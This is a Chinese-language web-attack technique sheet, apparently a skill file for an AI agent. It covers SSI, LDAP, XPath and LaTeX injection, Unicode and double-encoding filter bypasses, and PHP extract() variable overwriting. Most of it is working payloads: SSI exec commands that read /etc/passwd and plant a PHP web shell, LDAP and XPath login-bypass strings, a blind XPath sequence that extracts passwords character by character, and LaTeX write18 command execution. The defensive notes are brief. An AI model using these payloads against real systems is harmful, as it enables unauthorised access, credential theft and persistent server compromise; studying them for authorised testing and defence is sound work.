---
name: ssi-ldap-xpath-injection
description: >-
  SSI/LDAP/XPath 注入——Nginx/Apache SSI（.shtml）、LDAP 认证（AD/OpenLDAP/Java 目录服务）、XPath（XML/SOAP）或 PHP extract/变量变量时用；含机制、判据与 payload。
category: web
layer: technique
tags: [technique, web, ssi, ldap, xpath]
---

# 其他注入类型 — SSI、LDAP、XPath

## 1. SSI 注入
检测：注入 `<!--#echo var="DATE_LOCAL"-->`，响应含当前日期→SSI 启用且输入被解析。
前置条件：Apache mod_include + Options +Includes；扩展名 .shtml 或 `AddOutputFilter INCLUDES .html`；Nginx location 中 `ssi on;`；IIS 装 SSI。
关键 payload：
```text
<!--#exec cmd="id"-->
<!--#exec cmd="cat /etc/passwd"-->
<!--#exec cmd="ls -la"-->
<!--#include virtual="/etc/passwd"-->
<!--#include file="config.php"-->
<!--#echo var="DOCUMENT_ROOT"-->
<!--#echo var="SERVER_SOFTWARE"-->
<!--#echo var="REMOTE_ADDR"-->
<!--#exec cmd="echo '<?php system($_GET[c]);?>' > /var/www/html/shell.php"-->
```
```nginx
location / {
    ssi on;
    ssi_types text/shtml;
}
```
文件上传 SSI：上传 `shell.shtml` 含 `<!--#exec cmd="whoami"-->`，页面加载即执行。
测试位置：留言板、评论、论坛；含用户输入的错误页；接收用户数据的 .shtml 端点；文件上传 .shtml。

## 2. LDAP 注入
机制：`(&(uid=USER_INPUT)(password=PASS_INPUT))` → `(&(uid=admin)(|(password=*)(1=1)))(password=anything))`。
检测：Username `admin)(&)` / Password `anything` → `(&(uid=admin)(&))(password=anything))`，(&) 恒 TRUE；Username `*)(uid=*))(|(uid=*` → 列出所有用户。
过滤器模式：`(&(cn=INPUT)(objectClass=person))`、`(&(uid=INPUT)(userPassword=INPUT2))`；元字符 `*` 通配、`()` 分组、`&` AND、`|` OR、`!` NOT。
认证绕过：
- 空字节截断：Username `admin%00`（Burp 中 %2500→%00）→ `(&(uid=admin\00)(userPassword=...))` 跳过密码检查。
- 通配符：`*` / `*` → `(&(uid=*)(userPassword=*))` 匹配全部；逻辑闭合 Username `zhang)(|(&` / Password `1` → `(&(uid=zhang)(|(&)(userpassword=1)))` 恒 TRUE；`admin)(!(&(1=0))` / `anything` → `!(&(1=0))=TRUE`。
- 逐字符提取：`(&(uid=admin)(password=a*))` invalid、`(password=s*)` valid、`(password=se*)` valid → 逐字符推断。
- OR 过滤器：原始 `(|(o=backend)(o=frontend))`，注入 `type1=backend)(cn=*&type2=frontend&pattern=1` → `(|(o=backend)(cn=*)(o=frontend))` 泄露全部。
- 用户枚举：`(&(uid=*admin*)(objectClass=person))`、`(&(uid=*)(mail=*@company.com))`。
防御：参数化 LDAP（转义 `* ( ) \ NUL`）；用户名/密码拒绝 `*()&|!=`；绑定账户最小权限。

## 3. XPath 注入
机制：`//user[name='INPUT' and password='INPUT2']` → `//user[name='admin' or '1'='1' and password='anything' or '1'='1']`。
XML 数据存储：`<users><user><name>admin</name><password>s3cret</password><role>admin</role></user><user><name>guest</name><password>guest</password><role>user</role></user></users>`
认证绕过：Username `admin' or '1'='1` / Password `anything' or '1'='1` → 恒匹配返回首个用户。
盲注入分步（结果不可见时：绘制 XML 结构→提取数据）：
```text
' or count(/)=1 and '1'='1
' or count(/*)=1 and '1'='1
' or string-length(name(//*[1]))=5 and '1'='1
' or substring(name(//*[1]),1,1)='u' and '1'='1
' or count(/accounts)=1 and '1'='1
' or count(/accounts/user)>0 and '1'='1
' or count(/accounts/user)=2 and '1'='1
' or string-length(name(/accounts/*[1]))=4 and '1'='1
' or count(/accounts/user[1]/*)>0 and '1'='1
' or string-length(//user[1]/password)=6 or '1'='2
' or substring(//user[1]/password,1,1)='s' or '1'='2
' or substring(//user[1]/password,2,1)='e' or '1'='2
' or substring(//user[1]/password,3,1)='c' or '1'='2
```
易受攻击代码：
```php
$x_query = "/accounts/user[username='{$username}' and password='{$password}']";
$result = $xml->xpath($x_query);
if ($result) { /* 登录成功 */ }
```
有用函数：string-length(string)、substring(string,pos,len)、count(node-set)、name(node)、concat(str1,str2)、contains(str,substr)、starts-with(str,prefix)、normalize-space(str)。
XPath 2.0（若可用）：matches(string,regex)、lower-case(string)、tokenize(string,pattern)。
防御：参数化 XPath；拒绝 `' " ( ) / [ ] : * =`；认证改用真正数据库而非 XML 文件。

## 4. LaTeX 注入
目标：论文生成器、PDF 报告构建器、数学渲染。
文件读取：`\input{/etc/passwd}`、`\include{/etc/passwd}`、`\lstinputlisting{/etc/passwd}`；
```latex
\newread\file
\openin\file=/etc/passwd
\read\file to\line
\text{\line}
\closein\file
```
命令执行（需 `--shell-escape`）：`\immediate\write18{id > /tmp/output.txt}` + `\input{/tmp/output.txt}`；`\immediate\write18{cat /etc/passwd | base64 > /tmp/b64.txt}`；`\input{|id}`。
XSS（MathJax/KaTeX 客户端渲染）：`\href{javascript:alert(1)}{click}`。
检测：`$\frac{1}{2}$` 基础公式可渲染；`\input{/etc/hostname}` 文件包含；`\write18{id}` 命令执行。

## 5. 编码转换绕过
Unicode 规范化：NFKC 将 ﬀ (U+FB00)→"ff"、Ａ (U+FF21)→"A"；注册 `ⓐdmin` 过滤后→"admin"；密码重置 `Ａdmin`→匹配 "admin"。
Punycode/同形字：аpple.com（西里尔 а），xn--pple-43d.com→аpple.com；用于钓鱼、开放重定向/SSRF 域名校验绕过。
MySQL 排序：utf8_general_ci 视 'a' = 'ᵃ' (U+1D43)；`SELECT * FROM users WHERE username = 'ᵃdmin'` 匹配 'admin'。
Base64 歧义：同一串因字符集/填充解出不同结果，WAF 与应用解码器不同→畸形填充绕 WAF。
双重编码：`%252e%252e%252f` → `%2e%2e%2f` → `../`；WAF 解码一次、应用两次→绕过。

## 6. PHP 外部变量修改
```php
extract($_GET);  // ?auth=true&is_admin=1 → $auth="true", $is_admin="1"
extract($_GET);
include($template . ".php");  // ?template=../../../../etc/passwd%00
extract($_POST);  // 默认 EXTR_OVERWRITE，连 $db_password 也覆盖
extract($_POST, EXTR_SKIP);  // 不覆盖但创建全局变量
extract($_GET);  // PHP<8.1：?GLOBALS[admin]=1 → $GLOBALS['admin']=1；8.1+ 只读无效
```
检测模式：`extract($_GET)`、`extract($_POST)`、`extract($_REQUEST)`；`parse_str($query)` 无第二参数（导入当前作用域）；`import_request_variables()`（PHP 5.4 移除）；`$$variable` 变量变量。
